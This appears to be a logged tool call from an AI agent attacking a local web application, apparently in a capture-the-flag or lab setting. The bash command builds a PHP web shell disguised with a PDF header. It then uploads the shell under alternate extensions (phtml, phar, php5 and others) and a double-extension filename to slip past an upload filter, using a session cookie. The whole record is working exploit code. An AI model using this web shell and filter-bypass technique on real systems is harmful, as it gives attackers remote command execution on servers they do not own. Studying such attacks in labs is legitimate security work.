# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"echo '--- addtype test: file served raw, PHP not executing .pdf ext. Try .phtml/.phar or Apache conf bypass';\ncat \u003e /tmp/shell.pdhtml \u003c\u003c'EOF'\n%PDF-1.4\n\u003c?php echo \"SHELL_START\"; system($_GET['cmd']); echo \"SHELL_END\"; ?\u003e\nEOF\nfor ext in phtml phar php5 php7 pht phps; do\n  cp /tmp/shell.pdhtml /tmp/shell.$ext\n  code=$(curl -s -b 'PHPSESSID=jvadef3p461hbm1hnd2ovi20mj' -F 'invoice=@/tmp/shell.$ext;type=application/pdf' 'http://127.0.0.1:32827/upload.php' -o /tmp/up3.html -w '%{http_code}')\n  echo \"$ext upload: $(grep -oiE 'upload[^\u003c]{0,60}' /tmp/up3.html | head -1)\"\ndone\n# also try .pdf with .htaccess-like trick: filename with trailing dot or null byte\nprintf '%s' 'shell.pdf%00.php' | head -c 0\ncurl -s -b 'PHPSESSID=jvadef3p461hbm1hnd2ovi20mj' -F 'invoice=@/tmp/shell.php;filename=shell.php.pdf;type=application/pdf' 'http://127.0.0.1:32827/upload.php' -o /tmp/up4.html -w '%{http_code}\\n'\ngrep -oiE 'upload[^\u003c]{0,60}' /tmp/up4.html | head -3","timeout":60},"identifier":"try_php_ext_bypasses"}
```

